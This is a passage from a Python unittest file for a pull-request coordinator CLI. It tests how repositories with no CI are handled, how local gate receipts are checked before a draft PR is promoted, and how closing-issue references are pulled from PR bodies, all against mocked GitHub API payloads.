            self._scorecard_child_env(tmp)
            argv = ["--repo-dir", str(root), "scorecard"]

            text = io.StringIO()
            with redirect_stdout(text):
                self.assertEqual(self.cli.main(argv), 0)
            self.assertIn("Warning: human_escapes.jsonl could not be read", text.getvalue())

            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(self.cli.main([*argv, "--json"]), 0)
            warnings = json.loads(buf.getvalue())["dataWarnings"]
            self.assertEqual([w["kind"] for w in warnings], ["unreadable"])
            # The command read the project's runtime folder and wrote nothing into it.
            self.assertEqual(sorted(p.name for p in runtime.iterdir()), ["human_escapes.jsonl"])

    # --- "ci": "none": a repository with no CI at all ---------------------------------

    def _no_ci_node(
        self, *, draft: bool, approved: bool = False, lgtm: bool = True, contexts: Any = None
    ) -> dict[str, Any]:
        node = self._pr_node(
            draft=draft, committed="2026-11-07T12:00:00Z", ci_done="2026-11-07T12:02:00Z"
        )
        oid = node["headRefOid"]
        node["commits"]["nodes"][0]["commit"]["statusCheckRollup"] = (
            {"state": "PENDING", "contexts": {"nodes": contexts}} if contexts else None
        )
        if approved:
            node["reviewDecision"] = "APPROVED"
            node["reviews"] = {
                "nodes": [
                    {
                        "authorAssociation": "COLLABORATOR",
                        "author": {"login": "reviewer-a"},
                        "state": "APPROVED",
                        "submittedAt": "2026-11-07T12:20:00Z",
                        "commit": {"oid": oid},
                    }
                ]
            }
        if lgtm:
            node["comments"] = {
                "nodes": [
                    {
                        "authorAssociation": "OWNER",
                        "author": {"login": "leaddev"},
                        "body": f"### Adversarial Review (adv-rev-21)\nCommit: `{oid[:7]}`\nLGTM",
                        "createdAt": "2026-11-07T12:05:00Z",
                    }
                ]
            }
        return node

    def _write_receipt(self, root: Path, oid: str) -> None:
        rt = root / ".agents" / "coordinator" / "runtime"
        rt.mkdir(parents=True, exist_ok=True)
        with (rt / "gate_receipts.jsonl").open("a", encoding="utf-8") as fh:
            row = {"ts": "2026-11-07T12:01:00Z", "issue": 21, "head_oid": oid, "passed": True}
            fh.write(json.dumps(row) + "\n")

    def test_repo_without_ci_is_not_held_in_waiting_ci(self) -> None:
        now = "2026-11-07T12:30:00Z"
        head = "1111111" + ("a" * 33)

        # Default behaviour is unchanged: no status contexts means the PR waits for CI.
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            self._write_takeover(root, 101, "2026-11-07T12:10:00Z")
            self._write_receipt(root, head)
            row = self._run_prs(root, self._no_ci_node(draft=False, approved=True), now)
            self.assertEqual(row["next_action"], "WAITING_CI")
            self.assertFalse(row["ci_settled_5m"])
            self.assertFalse(row["ci_not_required"])
            self.assertTrue(row["ci_required"])

        for cfg in (
            {"ci": "none", "auto_merge": True},
            {"ci": "None", "auto_merge": True},
            {"ci_required": False, "auto_merge": True},
        ):
            with tempfile.TemporaryDirectory() as tmp:
                root = self._repo(tmp, cfg)
                self._write_takeover(root, 101, "2026-11-07T12:29:30Z")
                self._write_receipt(root, head)
                # Approved, mergeable, and gated locally on this commit: ready to merge,
                # with no settle wait even though the PR went Ready 30 seconds ago.
                row = self._run_prs(root, self._no_ci_node(draft=False, approved=True), now)
                self.assertEqual(row["next_action"], "READY_TO_MERGE", cfg)
                self.assertTrue(row["ci_settled_5m"])
                self.assertEqual(row["settle_seconds_remaining"], 0)
                self.assertTrue(row["ci_not_required"])
                self.assertFalse(row["ci_required"])
                self.assertEqual(row["passing_checks_count"], 0)
                # Not yet approved, with a reviewer configured: it waits on review, not CI.
                node = self._no_ci_node(draft=False)
                node["reviewRequests"] = {"nodes": [{"requestedReviewer": {"login": "alice"}}]}
                waiting = self._run_prs(root, node, now)
                self.assertNotIn("WAITING_CI", waiting["next_action"])
                self.assertNotIn("BOT_SETTLE", waiting["next_action"])

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"ci": "none"})
            self._write_takeover(root, 101, "2026-11-07T12:10:00Z")
            # With no CI, the local gate is the only proof the commit was tested. A head
            # with no receipt (or a receipt for an older commit) is held, and says why.
            self._write_receipt(root, "2222222" + ("b" * 33))
            row = self._run_prs(root, self._no_ci_node(draft=False, approved=True), now)
            self.assertEqual(row["next_action"], "WAITING_LOCAL_GATE")
            self.assertFalse(row["verified_local_gate_on_head"])
            # A Draft keeps its Draft status.
            draft = self._run_prs(root, self._no_ci_node(draft=True), now)
            self.assertEqual(draft["next_action"], "DRAFT_INTERNAL_LOOP")
            # If a check does show up on a PR, it is honoured as usual.
            self._write_receipt(root, head)
            pending = [{"__typename": "CheckRun", "name": "e2e", "status": "IN_PROGRESS"}]
            row = self._run_prs(
                root, self._no_ci_node(draft=False, approved=True, contexts=pending), now
            )
            self.assertEqual(row["next_action"], "WAITING_CI")
            self.assertFalse(row["ci_not_required"])

    def test_promote_ready_uses_the_local_gate_receipt_when_there_is_no_ci(self) -> None:
        head = "1111111" + ("a" * 33)

        def promote(root: Path) -> tuple[int, dict[str, Any], list[list[str]]]:
            gh_calls: list[list[str]] = []

            def fake_gh(gh_cli: str, gh_args: list[str], **_kw: Any) -> str:
                gh_calls.append(list(gh_args))
                return ""

            buf = io.StringIO()
            with (
                mock.patch.object(
                    self.cli,
                    "_fetch_open_prs_with_fallback",
                    return_value=([self._no_ci_node(draft=True)], None),
                ),
                mock.patch.object(self.cli, "run_gh_cli", side_effect=fake_gh),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "promote-ready",
                        "--pr",
                        "101",
                        "--no-fetch",
                        "--json",
                    ]
                )
            return rc, json.loads(buf.getvalue()), gh_calls

        # Without the setting, the missing CI check still blocks.
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            self._write_receipt(root, head)
            rc, out, gh_calls = promote(root)
            self.assertEqual(rc, 1)
            self.assertEqual([b["code"] for b in out["blockers"]], ["NO_PASSING_CHECKS"])
            self.assertEqual(gh_calls, [])

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"ci": "none"})
            # A receipt for an older commit is stale: refused, and nothing is changed.
            self._write_receipt(root, "2222222" + ("b" * 33))
            rc, out, gh_calls = promote(root)
            self.assertEqual(rc, 1)
            self.assertEqual(
                [b["code"] for b in out["blockers"]], ["LOCAL_GATE_NOT_VERIFIED_ON_HEAD"]
            )
            self.assertEqual(gh_calls, [])
            self.assertEqual(self.cli._read_takeover_times(root), {})
            # A fresh receipt for the head commit is enough.
            self._write_receipt(root, head)
            rc, out, gh_calls = promote(root)
            self.assertEqual((rc, out["promoted"], out["blockers"]), (0, True, []))
            self.assertEqual(gh_calls[0], ["pr", "ready", "101", "-R", "acme-org/widget-api"])
            self.assertIn(101, self.cli._read_takeover_times(root))

        # The blocker list itself: no CI check is asked for only when CI is not required.
        row = self._row(passing_checks_count=0, ci_not_required=True)
        self.assertEqual(self.cli.promote_ready_blockers(row), [])
        row = self._row(
            passing_checks_count=0, ci_not_required=True, verified_local_gate_on_head=False
        )
        self.assertEqual(
            [b["code"] for b in self.cli.promote_ready_blockers(row)],
            ["LOCAL_GATE_NOT_VERIFIED_ON_HEAD"],
        )

    def test_info_and_audit_report_the_ci_setting(self) -> None:
        def run(root: Path, *argv: str) -> tuple[int, dict[str, Any]]:
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main(["--repo-dir", str(root), *argv])
            return rc, json.loads(buf.getvalue())

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp)
            self.assertEqual(self.cli.DEFAULT_CONFIG["ci"], "auto")
            _, info = run(root, "info", "--json")
            self.assertEqual((info["ci"], info["ci_required"]), ("auto", True))
            # No workflow files and no setting: suggest declaring it.
            rc, audit = run(root, "audit-ci-parity", "--json")
            self.assertEqual(rc, 0)
            self.assertTrue(audit["passed"])
            self.assertEqual(audit["ci"], "auto")
            self.assertIn('"ci": "none"', audit["ci_hint"])
            # With a workflow file there is nothing to suggest.
            wf = root / ".github" / "workflows"
            wf.mkdir(parents=True)
            (wf / "ci.yml").write_text("jobs: {}\n", encoding="utf-8")
            _, audit = run(root, "audit-ci-parity", "--json")
            self.assertEqual(audit["ci_hint"], "")

        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"ci": "none"})
            _, info = run(root, "info", "--json")
            self.assertEqual((info["ci"], info["ci_required"]), ("none", False))
            _, audit = run(root, "audit-ci-parity", "--json")
            self.assertEqual((audit["ci"], audit["ci_hint"]), ("none", ""))
            # Declared "none" while workflows exist: point out the mismatch.
            wf = root / ".github" / "workflows"
            wf.mkdir(parents=True)
            (wf / "ci.yml").write_text("jobs: {}\n", encoding="utf-8")
            _, audit = run(root, "audit-ci-parity", "--json")
            self.assertIn("workflow", audit["ci_hint"])

    def test_repo_dir_is_accepted_before_or_after_the_subcommand(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self._repo(tmp, {"ci": "none"})
            outputs = []
            for argv in (
                ["--repo-dir", str(root), "info", "--json"],
                ["info", "--repo-dir", str(root), "--json"],
                ["info", "--json", f"--repo-dir={root}"],
                ["audit-ci-parity", "--repo-dir", str(root), "--json"],
            ):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(self.cli.main(argv), 0, argv)
                outputs.append(json.loads(buf.getvalue()))
            self.assertEqual(outputs[0]["ci"], "none")
            self.assertEqual(outputs[1]["ci"], "none")
            self.assertEqual(outputs[2]["repo_root"], outputs[0]["repo_root"])
            self.assertEqual(outputs[3]["ci"], "none")
            # Every subcommand takes the flag in the trailing position.
            parser = self.cli.build_parser()
            sub_action = next(a for a in parser._actions if getattr(a, "choices", None))
            for name, sp in sub_action.choices.items():
                self.assertIn("--repo-dir", sp._option_string_actions, name)


class ClosingIssueExtractionAndAttributionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.cli = load_coord_cli()

    def test_166_ac1_extract_pr_issue_refs_ignores_fenced_and_inline_code(self) -> None:
        body = (
            "Summary\n\n"
            "```text\n"
            "├── Ranked items (#1..#N): render per-group rows "
            "(fixes #15-#20 switch); hide empty rows\n"
            "fixes #21\n"
            "fixes #22\u2013#23\n"
            "```\n\n"
            "~~~\n"
            "fixes #16\n"
            "~~~\n\n"
            "Do not match `fixes #17` or `fixes #18-#19` inline.\n\n"
            "Closes #750.\n"
        )
        closing, related = self.cli.extract_pr_issue_refs(
            "fix: ignore `fixes #19` (#750)",
            body,
            "feat/750-sample-feature",
        )
        self.assertEqual(closing, {750})
        self.assertEqual(related, {750})

    def test_166_ac2_extract_pr_issue_refs_rejects_range_mentions_outside_code(self) -> None:
        body = (
            "Covers prose fixes #15-#20, fixes #16\u2013#21, fixes #17\u2014#22, "
            "fixes #18..#23, and fixes #19 - #24.\n"
            "Closes #750.\n"
        )
        closing, _ = self.cli.extract_pr_issue_refs(
            "Add ranked items (#750)", body, "feat/750-sample-feature"
        )
        self.assertEqual(closing, {750})

        prose_closing, _ = self.cli.extract_pr_issue_refs(
            "Fixes #750 - handle rank ranges", "", "feat/750-sample-feature"
        )
        self.assertEqual(prose_closing, {750})

    def test_166_ac3_prs_uses_graphql_closing_issues_references_and_rest_fallback(self) -> None:
        self.assertIn("closingIssuesReferences", self.cli._OPEN_PRS_GQL_QUERY)
        self.assertLessEqual(self.cli.estimate_graphql_query_cost(self.cli._OPEN_PRS_GQL_QUERY), 15)

        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'pass'"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            head_sha = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            gql_payload = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 810,
                                    "title": "Add ranked items",
                                    "body": "Prose mentions fixes #15.",
                                    "url": "https://github.com/acme-org/widget-api/pull/810",
                                    "isDraft": True,
                                    "headRefName": "feat/ranked-items",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "author": {"login": "dev"},
                                    "closingIssuesReferences": {"nodes": [{"number": 750}]},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:05:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": []}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "README.md"}],
                                    },
                                },
                                {
                                    "number": 811,
                                    "title": "Fallback regex when empty (#751)",
                                    "body": (
                                        "```text\nfixes #15-#20\n```\n"
                                        "Also `fixes #16` and fixes #17-#18.\n\nCloses #751."
                                    ),
                                    "url": "https://github.com/acme-org/widget-api/pull/811",
                                    "isDraft": True,
                                    "headRefName": "feat/751-fallback",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "author": {"login": "dev"},
                                    "closingIssuesReferences": {"nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:05:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": []}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "README.md"}],
                                    },
                                },
                            ]
                        }
                    }
                }
            }

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", return_value=gql_payload),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(
                    ["--repo-dir", str(work), "prs", "--no-fetch", "--no-cache", "--json"]
                )
            self.assertEqual(rc, 0)
            rows = {r["number"]: r for r in json.loads(buf.getvalue())}
            self.assertEqual(rows[810]["closing_issues"], [750])
            self.assertEqual(rows[811]["closing_issues"], [751])

            # REST fallback uses sanitized regex without closingIssuesReferences.
            def fake_rest(_gh_cli: str, endpoint: str, **_kw: Any) -> Any:
                if "pulls?state=open" in endpoint:
                    return [{"number": 812}]
                if endpoint.endswith("/pulls/812"):
                    return {
                        "number": 812,
                        "title": "REST PR (#752)",
                        "body": (
                            "```text\nfixes #15-#20\n```\n"
                            "`fixes #16` fixes #17\u2013#18\nCloses #752."
                        ),
                        "html_url": "https://github.com/acme-org/widget-api/pull/812",
                        "draft": True,
                        "mergeable": True,
                        "mergeable_state": "clean",
                        "head": {
                            "sha": head_sha,
                            "ref": "feat/752-rest",
                            "repo": {"full_name": "acme-org/widget-api", "fork": False},
                        },
                        "base": {"ref": "main", "repo": {"full_name": "acme-org/widget-api"}},
                        "user": {"login": "dev", "type": "User"},
                        "requested_reviewers": [],
                        "assignees": [],
                        "updated_at": "2026-11-11T04:05:00Z",
                    }
                if "/check-runs" in endpoint:
                    return {"total_count": 0, "check_runs": []}
                if "/status" in endpoint:
                    return {"total_count": 0, "statuses": []}
                return []

            rest_buf = io.StringIO()
            with (
                mock.patch.object(
                    self.cli, "gql", side_effect=RuntimeError("API rate limit exceeded")
                ),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=fake_rest),
                redirect_stdout(rest_buf),
            ):
                rc_rest = self.cli.main(
                    ["--repo-dir", str(work), "prs", "--no-fetch", "--no-cache", "--json"]
                )
            self.assertEqual(rc_rest, 0)
            rest_rows = json.loads(rest_buf.getvalue())
            self.assertEqual(len(rest_rows), 1)
            self.assertEqual(rest_rows[0]["closing_issues"], [752])

    def test_166_ac4_primary_issue_prefers_branch_or_title_for_ci_and_escape(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'pass'"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            head_sha = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            red_check = {
                "__typename": "CheckRun",
                "name": "unit-tests",
                "status": "COMPLETED",
                "conclusion": "FAILURE",
                "completedAt": "2026-11-11T04:05:50Z",
                "startedAt": "2026-11-11T04:05:20Z",
            }
            gql_payload = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 813,
                                    "title": "Add ranked items",
                                    "body": "Closes #15 and Closes #750.",
                                    "url": "https://github.com/acme-org/widget-api/pull/813",
                                    "isDraft": True,
                                    "headRefName": "feat/750-sample-feature",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "author": {"login": "dev"},
                                    "closingIssuesReferences": {
                                        "nodes": [{"number": 15}, {"number": 750}]
                                    },
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:05:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": [red_check]}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "README.md"}],
                                    },
                                },
                                {
                                    "number": 814,
                                    "title": "Title-only attribution (#753)",
                                    "body": "Closes #18 and Closes #753.",
                                    "url": "https://github.com/acme-org/widget-api/pull/814",
                                    "isDraft": True,
                                    "headRefName": "feat/ranked-items",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": None,
                                    "author": {"login": "dev"},
                                    "closingIssuesReferences": {
                                        "nodes": [{"number": 18}, {"number": 753}]
                                    },
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:05:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {"nodes": [red_check]}
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "reviewThreads": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "README.md"}],
                                    },
                                },
                                {
                                    "number": 817,
                                    "title": "Auto-escape branch preference",
                                    "body": "Closes #19 and Closes #755.",
                                    "url": "https://github.com/acme-org/widget-api/pull/817",
                                    "isDraft": False,
                                    "headRefName": "feat/755-auto-escape",
                                    "baseRefName": "main",
                                    "headRefOid": head_sha,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": "CHANGES_REQUESTED",
                                    "author": {"login": "dev"},
                                    "closingIssuesReferences": {
                                        "nodes": [{"number": 19}, {"number": 755}]
                                    },
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_sha,
                                                    "committedDate": "2026-11-11T04:02:00Z",
                                                    "statusCheckRollup": {
                                                        "contexts": {
                                                            "nodes": [
                                                                {
                                                                    "__typename": "CheckRun",
                                                                    "name": "unit-tests",
                                                                    "status": "COMPLETED",
                                                                    "conclusion": "SUCCESS",
                                                                    "completedAt": (
                                                                        "2026-11-11T04:03:00Z"
                                                                    ),
                                                                    "startedAt": (
                                                                        "2026-11-11T04:02:30Z"
                                                                    ),
                                                                }
                                                            ]
                                                        }
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "reviews": {
                                        "nodes": [
                                            {
                                                "authorAssociation": "OWNER",
                                                "author": {
                                                    "__typename": "User",
                                                    "login": "human-reviewer",
                                                },
                                                "state": "CHANGES_REQUESTED",
                                                "body": "Handle empty inputs.",
                                                "submittedAt": "2026-11-11T04:04:00Z",
                                                "commit": {"oid": head_sha},
                                            }
                                        ]
                                    },
                                    "reviewThreads": {"nodes": []},
                                    "comments": {
                                        "nodes": [
                                            {
                                                "authorAssociation": "OWNER",
                                                "author": {
                                                    "__typename": "User",
                                                    "login": "leaddev",
                                                },
                                                "body": (
                                                    "### Adversarial Review (adv-rev-755)\n"
                                                    f"Commit: `{head_sha[:7]}`\nLGTM"
                                                ),
                                                "createdAt": "2026-11-11T03:59:00Z",
                                            }
                                        ]
                                    },
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "README.md"}],
                                    },
                                },
                            ]
                        }
                    }
                }
            }

            rt_dir = cfg_dir / "runtime"
            rt_dir.mkdir(parents=True, exist_ok=True)
            (rt_dir / "transitions.jsonl").write_text(
                json.dumps(
                    {
                        "seq": 1,
                        "ts": "2026-11-11T04:00:00Z",
                        "issue": 755,
                        "pr": 817,
                        "event": "TAKEOVER",
                        "agent": "coordinator",
                    }
                )
                + "\n",
                encoding="utf-8",
            )

            def fake_ci_details(
                _remote: object, pr_num: int, *, gh_cli: str
            ) -> tuple[dict, dict[str, str]]:
                return (
                    {
                        "number": pr_num,
                        "title": "PR",
                        "headRefName": "feat/750-sample-feature"
                        if pr_num == 813
                        else "feat/ranked-items",
                        "headRefOid": head_sha,
                        "labels": [],
                        "files": [{"path": "README.md"}],
                        "statusCheckRollup": [
                            {
                                "name": "unit-tests",
                                "workflowName": "ci",
                                "status": "COMPLETED",
                                "conclusion": "FAILURE",
                                "detailsUrl": (
                                    "https://github.com/acme-org/widget-api/actions/runs/1/job/1"
                                ),
                            }
                        ],
                    },
                    {"unit-tests": "AssertionError"},
                )

            with (
                mock.patch.object(self.cli, "gql", return_value=gql_payload),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                mock.patch.object(
                    self.cli, "_fetch_pr_ci_failure_details", side_effect=fake_ci_details
                ),
                redirect_stdout(io.StringIO()),
            ):
                self.cli.main(
                    ["--repo-dir", str(work), "prs", "--no-fetch", "--no-cache", "--json"]
                )

            ci_buf = io.StringIO()
            with redirect_stdout(ci_buf):
                self.cli.main(["--repo-dir", str(work), "ci-failures", "--undistilled", "--json"])
            by_pr = {row["pr"]: row for row in json.loads(ci_buf.getvalue())}
            self.assertEqual(by_pr[813]["issue"], 750)
            self.assertEqual(by_pr[814]["issue"], 753)

            auto_esc_buf = io.StringIO()
            with redirect_stdout(auto_esc_buf):
                self.cli.main(["--repo-dir", str(work), "escapes", "--undistilled", "--json"])
            auto_esc_by_pr = {row["pr"]: row for row in json.loads(auto_esc_buf.getvalue())}
            self.assertEqual(auto_esc_by_pr[817]["issue"], 755)

            # Escape attribution via `record-escape --json` prefers branch-only and title-only.
            escape_pr_branch = {
                "number": 815,
                "title": "Add ranked items",
                "body": "Closes #15 and Closes #750.",
                "state": "MERGED",
                "merged": True,
                "headRefName": "feat/750-sample-feature",
                "headRefOid": head_sha,
                "author": {"login": "leaddev"},
                "comments": {
                    "nodes": [
                        {
                            "authorAssociation": "OWNER",
                            "author": {"login": "leaddev"},
                            "body": (
                                "### Adversarial Review (adv-rev-750)\n"
                                f"Commit: `{head_sha[:7]}`\nLGTM"
                            ),
                            "createdAt": "2026-11-07T11:00:00Z",
                        }
                    ]
                },
                "reviews": {
                    "nodes": [
                        {
                            "authorAssociation": "OWNER",
                            "author": {"login": "human-reviewer"},
                            "state": "CHANGES_REQUESTED",
                            "body": "Please add range guard.",
                            "submittedAt": "2026-11-07T12:00:00Z",
                            "commit": {"oid": head_sha},
                        }
                    ]
                },
                "reviewThreads": {"nodes": []},
                "commits": {"nodes": []},
                "files": {"nodes": [{"path": "README.md"}]},
            }
            escape_pr_title = {
                **escape_pr_branch,
                "number": 816,
                "title": "Add ranked items (#754)",
                "body": "Closes #18 and Closes #754.",
                "headRefName": "feat/ranked-items",
            }

            def fake_escape_gql(query: str, **kwargs: Any) -> dict[str, Any]:
                if "pullRequest(" in query:
                    pr_num = kwargs.get("pr")
                    node = escape_pr_branch if pr_num == 815 else escape_pr_title
                    return {"data": {"repository": {"pullRequest": node}}}
                return {
                    "data": {
                        "repository": {
                            "issue": {"number": kwargs.get("i"), "labels": {"nodes": []}}
                        }
                    }
                }

            for pr_num, expected_issue in ((815, 750), (816, 754)):
                esc_buf = io.StringIO()
                with (
                    mock.patch.object(self.cli, "gql", side_effect=fake_escape_gql),
                    redirect_stdout(esc_buf),
                ):
                    rc_esc = self.cli.main(
                        ["--repo-dir", str(work), "record-escape", "--pr", str(pr_num), "--json"]
                    )
                self.assertEqual(rc_esc, 0)
                esc_data = json.loads(esc_buf.getvalue())
                self.assertTrue(esc_data["recorded"])
                self.assertEqual(esc_data["escape"]["issue"], expected_issue)


if __name__ == "__main__":
    unittest.main()
